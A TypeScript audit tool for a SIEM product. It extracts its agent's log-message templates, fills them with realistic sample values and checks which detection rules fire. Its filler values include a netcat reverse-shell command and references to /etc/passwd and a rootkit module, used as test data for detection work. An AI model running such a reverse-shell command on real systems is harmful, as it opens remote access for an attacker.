/**
 * Does anything ALERT on the telemetry our own agent produces?
 *
 * The rule-vocabulary audit answers a narrower question for third-party log
 * sources, and it is the wrong question for a deployment that cannot collect
 * from those sources. The ExSIEM agent is the telemetry an operator will
 * actually have, and a module that ships, runs, and produces events nothing
 * reacts to is doing work nobody ever sees.
 *
 * AN AGENT EVENT HAS THREE POSSIBLE FATES, decided by its CATEGORY at
 * POST /api/agents/logs, and asking only about rules gets two of them wrong:
 *
 *   TELEMETRY  category in AGENT_TELEMETRY_CATEGORIES (routes.ts) — written
 *              straight to the log store, bypassing processIngestedLogs. No
 *              correlation rule ever sees it. A rule written against one of
 *              these messages is DEAD ON ARRIVAL, so "no rule matches" is not
 *              a gap here; it is the design.
 *   PROMOTED   category in AGENT_DETECTION_CATEGORIES (agentDetectionAlerts.ts)
 *              — turned into an alert on its category and level, with no rule
 *              involved. "No rule matches" does not mean "no alert".
 *   RULE-ONLY  neither — the event reaches the correlation engine and NOTHING
 *              else looks at it. Here, and only here, a message no rule matches
 *              is a real gap.
 *
 * An earlier version of this tool reported only the rule route. Four rules were
 * written against its output for events that were already PROMOTED, and each
 * raised a second alert for one event on the highest-severity signals the agent
 * has. That is why the fate is computed here rather than left to the reader.
 *
 * Method: take the message templates the agent emits (read from the source, not
 * invented), fill their interpolations with realistic values, and run every
 * enabled rule against the result — then report the result against the fate.
 *
 * A gap in the RULE-ONLY bucket is a CANDIDATE, not a proven defect: a rule may
 * key on a structured field rather than the message text. Confirm before acting.
 *
 * Usage: npx tsx tools/audit-agent-rule-coverage.ts
 */
if (!process.env.SESSION_SECRET) process.env.SESSION_SECRET = "x".repeat(48);
if (!process.env.FIELD_ENCRYPTION_KEY) process.env.FIELD_ENCRYPTION_KEY = "x".repeat(64);
process.env.EXSIEM_OFFLINE = process.env.EXSIEM_OFFLINE || "true";

import { readFileSync, readdirSync } from "fs";
import { join } from "path";

const AGENT_DIR = join(process.cwd(), "agent");

/**
 * Choose a realistic value for one `${...}` expression, keyed on what the
 * expression MENTIONS. Substitutions are ordered most-specific first: `targetComm`
 * contains "comm", and `raddr` contains "addr", so a loose earlier rule would
 * swallow them.
 */
function fillerFor(expr: string): string {
  const e = expr.toLowerCase();
  // A ternary whose branches are literal text is not a value slot — it is prose
  // the message really does emit. Prefer the truthy branch so the interesting
  // half of the message survives (" (possible defense evasion / agent tamper)"),
  // because that is the half a rule would key on.
  // fill(), not the raw branch: the branch is a template literal in its own
  // right and may carry `${...}` slots of its own.
  const tern = /^[^?]*\?\s*(['"`])((?:(?!\1)[\s\S])*)\1\s*:/.exec(expr);
  if (tern) return fill(tern[2]);
  if (/sig(nal)?name|\bsigname\b/.test(e)) return "SIGKILL";
  if (/targetcomm/.test(e)) return "falcon-sensor";
  if (/\bcomm\b|\bexe\b|\bimage\b|\bprocess\b|\bbin\b|\bproc\b/.test(e)) return "/usr/bin/nc";
  if (/\bcmd\b|command|cmdline/.test(e)) return "nc -e /bin/bash 10.0.0.5 4444";
  if (/\bkey\b|registry|reg_/.test(e)) return "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
  if (/module|\bmod\b/.test(e)) return "rootkit_lkm";
  if (/path|\bfile\b|mount/.test(e)) return "/etc/passwd";
  if (/\bhash\b|sha\d*|md5/.test(e)) return "9b74c9897bac770ffc029102a200c5de2a3d4e5f60718293a4b5c6d7e8f90112";
  if (/domain|\bdns\b|query|fqdn/.test(e)) return "evil.example.test";
  if (/raddr|laddr|\baddr\b|\bip\b/.test(e)) return "203.0.113.7";
  if (/rport|lport|port/.test(e)) return "4444";
  if (/\buid\b|user|account|owner/.test(e)) return "root";
  if (/host|node|agent(name|id)?/.test(e)) return "web01";
  if (/\bpid\b|target/.test(e)) return "1337";
  if (/\bcode\b|\bn\b|count|total|cap/.test(e)) return "3";
  return "x";
}

/**
 * Expand a template literal's `${...}` slots, brace-matching rather than
 * regex-matching.
 *
 * WHY NOT A REGEX. The previous `\$\{[^}]*\}` stopped at the FIRST `}`, so a
 * nested slot like `${cmd ? ` — ${clip(cmd, 200)}` : ""}` was cut in half and
 * the remainder left as literal `: ""}` inside the message. Combined with the
 * extractor truncating at the `"` inside `${comm || "pid " + pid}`, every one of
 * the fifteen kernel-telemetry messages was tested as a fragment ending in
 * `${comm || ` — a string no rule could ever match. The tool then reported 14 of
 * 15 as uncovered. That is a harness artifact presented as a product gap, which
 * is worse than no report at all.
 */
function fill(t: string): string {
  let out = "";
  for (let i = 0; i < t.length; ) {
    const start = t.indexOf("${", i);
    if (start < 0) { out += t.slice(i); break; }
    out += t.slice(i, start);
    let depth = 0, j = start + 1;
    for (; j < t.length; j++) {
      const c = t[j];
      if (c === "`" || c === '"' || c === "'") { j = skipString(t, j); continue; }
      if (c === "{") depth++;
      else if (c === "}") { depth--; if (depth === 0) break; }
    }
    if (j >= t.length) { out += t.slice(start); break; } // unbalanced — leave as-is
    out += fillerFor(fill(t.slice(start + 2, j))); // inner slots first
    i = j + 1;
  }
  return out;
}

/** Index of the closing quote for the string literal starting at `i`. */
function skipString(s: string, i: number): number {
  const q = s[i];
  for (let j = i + 1; j < s.length; j++) {
    if (s[j] === "\\") { j++; continue; }
    if (s[j] === "$" && q === "`" && s[j + 1] === "{") { // nested template slot
      let d = 0;
      for (j = j + 1; j < s.length; j++) {
        if (s[j] === "{") d++;
        else if (s[j] === "}") { d--; if (d === 0) break; }
      }
      continue;
    }
    if (s[j] === q) return j;
  }
  return s.length;
}

/**
 * Read one string/template literal starting at `i` (which must be its opening
 * quote) and return the raw contents plus the index just past the close.
 */
function readLiteral(src: string, i: number): { body: string; end: number } {
  const close = skipString(src, i);
  return { body: src.slice(i + 1, close), end: close + 1 };
}

/**
 * Read the whole `message:` VALUE expression — up to the comma that ends the
 * property — respecting strings and nesting.
 */
function readExpression(src: string, i: number): string {
  let depth = 0;
  for (let j = i; j < src.length; j++) {
    const c = src[j];
    if (c === "`" || c === '"' || c === "'") { j = skipString(src, j); continue; }
    if (c === "(" || c === "[" || c === "{") depth++;
    else if (c === ")" || c === "]" || c === "}") { if (depth === 0) return src.slice(i, j); depth--; }
    else if (c === "," && depth === 0) return src.slice(i, j);
    else if (c === "\n" && depth === 0 && /^\s*\w+:/.test(src.slice(j + 1, j + 40))) return src.slice(i, j);
  }
  return src.slice(i);
}

/** Split an expression on `+` operators at nesting depth 0. */
function splitTopLevelPlus(expr: string): string[] {
  const parts: string[] = [];
  let depth = 0, start = 0;
  for (let j = 0; j < expr.length; j++) {
    const c = expr[j];
    if (c === "`" || c === '"' || c === "'") { j = skipString(expr, j); continue; }
    if (c === "(" || c === "[" || c === "{") depth++;
    else if (c === ")" || c === "]" || c === "}") depth--;
    else if (c === "+" && depth === 0) { parts.push(expr.slice(start, j)); start = j + 1; }
  }
  parts.push(expr.slice(start));
  return parts.map((p) => p.trim()).filter(Boolean);
}

/**
 * The possible texts one operand can contribute.
 *
 * A ternary whose branches are literals contributes BOTH, because the two
 * branches are two different things the operator will see and a rule may need
 * to treat them differently. The self-protection stop-signal message is exactly
 * that case: the base literal ends at "stop signal", and a suffix concatenated
 * OUTSIDE the template chooses between " (managed / expected stop)" and
 * " — UNEXPECTED, possible tamper". Reading only the literal loses the very
 * word — UNEXPECTED — that separates a routine `systemctl restart` from
 * someone killing the agent.
 */
function operandVariants(op: string): string[] {
  const t = op.trim().replace(/^\((.*)\)$/s, "$1").trim();
  if (/^[`"']/.test(t)) return [fill(readLiteral(t, 0).body)];
  // cond ? <branch> : <branch>, where either branch may itself be a ternary —
  // agent/exsiem-agent.js nests them (completed ? " (N rows)" : (error ? ": E" : "")).
  // Recursing is what keeps a nested branch's own `${...}` slots expanded; the
  // flat version returned the inner literal verbatim and control 2 caught it.
  const q = indexAtDepth0(t, "?");
  if (q > 0) {
    const c = indexAtDepth0(t, ":", q + 1);
    if (c > q) return [...operandVariants(t.slice(q + 1, c)), ...operandVariants(t.slice(c + 1))];
  }
  return [fillerFor(t)];
}

function indexAtDepth0(s: string, ch: string, from = 0): number {
  let depth = 0;
  for (let j = from; j < s.length; j++) {
    const c = s[j];
    if (c === "`" || c === '"' || c === "'") { j = skipString(s, j); continue; }
    if (c === "(" || c === "[" || c === "{") depth++;
    else if (c === ")" || c === "]" || c === "}") depth--;
    else if (c === ch && depth === 0) return j;
  }
  return -1;
}

const MAX_VARIANTS = 4;

/**
 * The categories a module stamps on its events, read from its source.
 *
 * Most modules use exactly one. exsiem-agent and exsiem-ktelemetry use several,
 * and exsiem-otlp computes its category from the incoming OTLP scope name, so
 * none of the three can be answered with a single value — they are reported as
 * MIXED rather than guessed at.
 */
export function categoriesOf(src: string): string[] {
  return [...new Set([...src.matchAll(/category:\s*["']([a-z0-9-]+)["']/g)].map((m) => m[1]))].sort();
}

/**
 * True when this `message:` is an EVENT the agent enqueues, rather than an HTTP
 * response body.
 *
 * exsiem-otlp answers 401/405/413 with `res.end(JSON.stringify({ message: … }))`.
 * Those strings are what the receiver says to a caller, not telemetry, and the
 * tool reported every one of them as "agent telemetry no rule reacts to".
 *
 * WHY THIS IS NOT A FIXED LOOKBACK ANY MORE. It used to require `message:` to be
 * the FIRST key after the opening brace, within 90 characters. That held only
 * while every such body was a one-liner. The retryable OTLP refusal added in
 * 2.1341.0 puts `code: 14` first, with a comment, and spreads the object over
 * six lines — so the window saw an ordinary object literal, the tool filed the
 * refusal text as agent telemetry, and CI went red on main for a response body
 * that is no more telemetry than the other eight.
 *
 * So: look back far enough to clear a multi-line body, find the nearest
 * response-writing call, and ask whether we are still INSIDE the object it
 * opened — an unbalanced `{` between that call and this key. A `message:` in an
 * object that has already been closed is a different object, and an event.
 */
function isEnqueuedEvent(src: string, at: number): boolean {
  const WINDOW = 600;
  const before = src.slice(Math.max(0, at - WINDOW), at);
  const calls = [...before.matchAll(/(?:JSON\.stringify|res\.end|writeHead|\.json)\s*\(/g)];
  if (calls.length === 0) return true;                       // no response call in reach
  const from = calls[calls.length - 1].index! + calls[calls.length - 1][0].length;
  const tail = before.slice(from);
  let depth = 0;
  for (const c of tail) { if (c === "{") depth++; else if (c === "}") depth--; }
  return depth <= 0;                                         // still open → a response body
}

/**
 * Modules that do NOT stamp their own category: they return findings, and
 * exsiem-agent.js wraps each one into an event under a fixed category.
 *
 * Recorded explicitly rather than inferred, and CHECKED against the wrapper's
 * source in resolveWrappedCategories() — a silent miss here would classify a
 * promoted module as one needing a rule, which is how the four duplicate rules
 * were written in the first place.
 */
const WRAPPED_CATEGORY: Record<string, string> = {
  "exsiem-rootcheck": "rootcheck",
};

function resolveWrappedCategories(): void {
  const wrapper = readFileSync(join(AGENT_DIR, "exsiem-agent.js"), "utf8");
  for (const [mod, cat] of Object.entries(WRAPPED_CATEGORY)) {
    if (!new RegExp(`category:\\s*["']${cat}["']`).test(wrapper)) {
      console.log(`❌ ${mod} is recorded as wrapped under category "${cat}", but exsiem-agent.js never sets it.`);
      console.log("   Refusing to report: the fate of every message from that module would be wrong.");
      process.exit(1);
    }
  }
}

/**
 * The category on the SAME object literal as this message, when there is one.
 *
 * Scans forward to the end of the enclosing object. exsiem-agent.js emits under
 * nine different categories — four of them TELEMETRY, which a rule can never
 * see — so a module-level answer is not good enough there. Modules that build
 * the category into a shared `base` object (exsiem-ktelemetry) return null here
 * and fall back to the module's set, which is uniform for them anyway.
 */
function categoryAt(src: string, at: number): string | null {
  let depth = 0;
  for (let j = at; j < src.length && j < at + 4000; j++) {
    const c = src[j];
    if (c === "`" || c === '"' || c === "'") { j = skipString(src, j); continue; }
    if (c === "{" || c === "[" || c === "(") depth++;
    else if (c === "}" || c === "]" || c === ")") { if (depth === 0) { const w = src.slice(at, j); const m = /category:\s*["']([a-z0-9-]+)["']/.exec(w); return m ? m[1] : null; } depth--; }
  }
  return null;
}

/** Message templates, read out of the agent source rather than hand-written. */
export function templates(): Array<{ module: string; text: string; category: string | null }> {
  const out: Array<{ module: string; text: string; category: string | null }> = [];
  for (const f of readdirSync(AGENT_DIR).filter((n) => n.startsWith("exsiem-") && n.endsWith(".js"))) {
    const src = readFileSync(join(AGENT_DIR, f), "utf8");
    const modName = f.replace(/\.js$/, "");
    const modCats = categoriesOf(src);
    const seen = new Set<string>();
    // Two shapes. `message:` covers events built as object literals. The second
    // covers queueMetaEvent(kind, message, level, metadata), which passes the
    // text POSITIONALLY — every queue-health event the agent emits, including
    // all four "events discarded and unrecoverable" reports, is invisible to a
    // `message:`-only reader.
    const sites = [
      ...[...src.matchAll(/message:\s*(?=[`"'])/g)].map((m) => ({ at: m.index!, start: m.index! + m[0].length })),
      ...[...src.matchAll(/queueMetaEvent\(\s*(?:[`"'][^`"']*[`"']|\w+)\s*,\s*(?=[`"'])/g)]
        .map((m) => ({ at: m.index!, start: m.index! + m[0].length, viaMeta: true })),
    ].sort((a, b) => a.start - b.start) as Array<{ at: number; start: number; viaMeta?: boolean }>;
    // queueMetaEvent hardcodes the category inside its OWN body, so the call
    // site has none to read. Take it from that body rather than guessing — every
    // queue-health event, including all four event-loss reports, lands here.
    const metaCat = /function queueMetaEvent[\s\S]{0,400}?category:\s*["']([a-z0-9-]+)["']/.exec(src)?.[1] ?? null;
    for (const site of sites) {
      const m = { index: site.at, 0: "", length: 0 } as unknown as RegExpMatchArray & { index: number };
      if (!isEnqueuedEvent(src, site.at)) continue;
      const category =
        (site.viaMeta ? metaCat : null) ??
        categoryAt(src, site.at) ??
        WRAPPED_CATEGORY[modName] ??
        (modCats.length === 1 ? modCats[0] : null);
      const expr = readExpression(src, site.start);
      if (expr.length > 1200) continue;
      let combos: string[] = [""];
      for (const op of splitTopLevelPlus(expr)) {
        const vs = operandVariants(op);
        const next: string[] = [];
        for (const base of combos) for (const v of vs) next.push(base + v);
        combos = next.length > MAX_VARIANTS ? next.slice(0, MAX_VARIANTS) : next;
      }
      for (const raw of combos) {
        const t = raw.replace(/\s+/g, " ").trim();
        if (t.length < 12 || t.length > 400) continue;
        if (seen.has(t.slice(0, 60))) continue;
        seen.add(t.slice(0, 60));
        out.push({ module: modName, text: t, category });
      }
    }
  }
  return out;
}

async function main(): Promise<void> {
  const rp: any = await import("../server/realtimePipeline");
  if (!(await rp.ensureRulesLoaded?.(60_000))) {
    console.log("❌ rules did not load — is the DB seeded and DATABASE_URL set?");
    process.exit(1);
  }
  // ── Control: prove the matcher works before trusting any zero ────────────
  // A message that is known to match shipped rules. If this scores zero the
  // harness is broken and every result below is meaningless, so stop rather than
  // print a table of zeros that reads like a product finding.
  const control = rp._fullScanMatchIds({
    message: "[550] Integrity checksum changed. file=/etc/passwd event=modified owner=root",
    tenantId: "default",
  });
  if (!control || control.size === 0) {
    console.log("❌ control message matched 0 rules — the matcher or rule set is not working.");
    console.log("   Refusing to report coverage: a uniform zero here is a harness fault, not a gap.");
    process.exit(1);
  }

  resolveWrappedCategories();
  const tmpl = templates();

  // ── Control 2: the extracted messages must be WHOLE ──────────────────────
  // A truncated template is a string no rule can match, and it lands in the
  // report as a gap. The first version of this tool cut every message at the
  // quote inside `${comm || "pid " + pid}` and duly reported 14 of 15 kernel
  // messages uncovered — an artifact of its own extractor. Any residue of an
  // unexpanded expression means the reader is wrong; say so instead of counting
  // it.
  const malformed = tmpl.filter((t) => /\$\{|\|\|\s*$|\?\s*$|`/.test(t.text));
  if (malformed.length > 0) {
    console.log(`❌ ${malformed.length} extracted message(s) are truncated or still hold an unexpanded expression.`);
    for (const m of malformed.slice(0, 8)) console.log(`   ${m.module}: ${m.text.slice(0, 110)}`);
    console.log("   Refusing to report coverage: these can never match, and would be filed as gaps.");
    process.exit(1);
  }

  // ── The fate of each module's events, from the REAL sets ────────────────
  // Imported, not copied: a stale copy would tell an author a rule is missing
  // for a category whose events never reach the correlation engine at all.
  const { AGENT_DETECTION_CATEGORIES } = await import("../server/agentDetectionAlerts");
  const { AGENT_TELEMETRY_CATEGORIES } = await import("../server/routes");

  type Fate = "TELEMETRY" | "PROMOTED" | "RULE-ONLY" | "UNKNOWN";
  // Per MESSAGE, not per module. exsiem-agent emits under nine categories, four
  // of them TELEMETRY — a module-level verdict there would call eleven messages
  // "needs review" when most of them can never reach a rule at all.
  const fateOfCategory = (cat: string | null): Fate =>
    cat === null ? "UNKNOWN"
    : AGENT_TELEMETRY_CATEGORIES.has(cat) ? "TELEMETRY"
    : AGENT_DETECTION_CATEGORIES.has(cat) ? "PROMOTED"
    : "RULE-ONLY";

  // When the per-message category cannot be read — exsiem-ktelemetry builds it
  // into a shared `base` object far from each message — fall back to the MODULE's
  // set, but only when every category in it lands on the same fate. All six of
  // ktelemetry's are PROMOTED, so its messages are answerable; exsiem-agent's
  // nine straddle three fates, so its unresolved message stays UNKNOWN rather
  // than being guessed at.
  const moduleFate = new Map<string, Fate>();
  for (const f of readdirSync(AGENT_DIR).filter((n) => n.startsWith("exsiem-") && n.endsWith(".js"))) {
    const cats = categoriesOf(readFileSync(join(AGENT_DIR, f), "utf8"));
    if (cats.length === 0) continue;
    const fates = new Set(cats.map(fateOfCategory));
    if (fates.size === 1) moduleFate.set(f.replace(/\.js$/, ""), [...fates][0]);
  }
  const fateOfMessage = (mod: string, cat: string | null): Fate => {
    const direct = fateOfCategory(cat);
    return direct === "UNKNOWN" ? (moduleFate.get(mod) ?? "UNKNOWN") : direct;
  };

  console.log("\n═══════════════════════════════════════════════════════════════");
  console.log("  Does anything alert on OUR OWN agent's telemetry?");
  console.log("═══════════════════════════════════════════════════════════════");
  console.log(`  message templates : ${tmpl.length} (read from agent/ source, all fully expanded)`);

  const byKey = new Map<string, { mod: string; cat: string; fate: Fate; total: number; covered: number; uncovered: string[] }>();
  for (const t of tmpl) {
    const fate = fateOfMessage(t.module, t.category);
    const key = `${t.module}\u0000${t.category ?? "?"}`;
    const entry = byKey.get(key) ?? { mod: t.module, cat: t.category ?? "(from module)", fate, total: 0, covered: 0, uncovered: [] };
    entry.total++;
    // _fullScanMatchIds returns a SET. An earlier version of this tool read
    // `.length`, which is undefined on a Set, so every template scored zero and
    // the report claimed no rule reacts to any agent telemetry at all. A uniform
    // zero across every module is the signature of a broken harness, not a
    // finding — which is why the control above exists.
    const ids: Set<string> = rp._fullScanMatchIds({ message: t.text, tenantId: "default" });
    if (ids.size > 0) entry.covered++;
    else entry.uncovered.push(t.text.slice(0, 96));
    byKey.set(key, entry);
  }

  const NOTE: Record<Fate, string> = {
    "RULE-ONLY": "a rule is the ONLY route to an alert — a miss here is a real gap",
    "PROMOTED":  "alerted on its category, no rule needed — a miss is NOT a gap",
    "TELEMETRY": "bypasses the correlation engine — a rule here would be DEAD",
    "UNKNOWN":   "category not resolvable from source — review by hand",
  };
  const ORDER: Fate[] = ["RULE-ONLY", "UNKNOWN", "PROMOTED", "TELEMETRY"];

  const rows = [...byKey.values()].sort(
    (a, b) => ORDER.indexOf(a.fate) - ORDER.indexOf(b.fate) || a.mod.localeCompare(b.mod) || a.cat.localeCompare(b.cat),
  );

  let realGaps = 0, needsReview = 0;
  let lastFate = "";
  for (const r of rows) {
    if (r.fate !== lastFate) { console.log(`\n  ${r.fate}  — ${NOTE[r.fate]}`); lastFate = r.fate; }
    if (r.fate === "RULE-ONLY") realGaps += r.uncovered.length;
    if (r.fate === "UNKNOWN") needsReview += r.uncovered.length;
    console.log(`    ${r.mod.padEnd(22)} ${r.cat.padEnd(18)} ${String(r.covered).padStart(2)}/${r.total} matched a rule`);
  }

  console.log("\n───────────────────────────────────────────────────────────────");
  console.log(`  REAL GAPS (rule is the only route, nothing matches) : ${realGaps}`);
  console.log(`  category unresolved, review by hand                 : ${needsReview}`);
  console.log("───────────────────────────────────────────────────────────────");

  for (const r of rows) {
    if (r.fate !== "RULE-ONLY" && r.fate !== "UNKNOWN") continue;
    if (r.uncovered.length === 0) continue;
    console.log(`\n  · ${r.mod}  [${r.fate}: ${r.cat}]  (${r.uncovered.length} of ${r.total} matched no rule)`);
    for (const u of r.uncovered) console.log(`      ${u}`);
  }

  console.log("\n  Read before acting. A RULE-ONLY miss is a candidate, not a proven");
  console.log("  defect — a rule may key on a structured field rather than the message.");
  console.log("  A PROMOTED miss is NOT a gap: writing a rule for one of those adds a");
  console.log("  SECOND alert to an event that already has one.");
  process.exit(0);
}

// Only when run directly. tests/agent-telemetry-rules.test.ts imports templates()
// so it asserts against the wording the agent REALLY emits, read from agent/ at
// test time — a hand-copied string in the test would keep passing after someone
// rewords the agent and the rule stopped matching.
const _invokedDirectly =
  typeof process.argv[1] === "string" && import.meta.url.endsWith(process.argv[1].replace(/^.*?(?=\/tools\/)/, ""));
if (_invokedDirectly) main().catch((e) => { console.error(e); process.exit(1); });
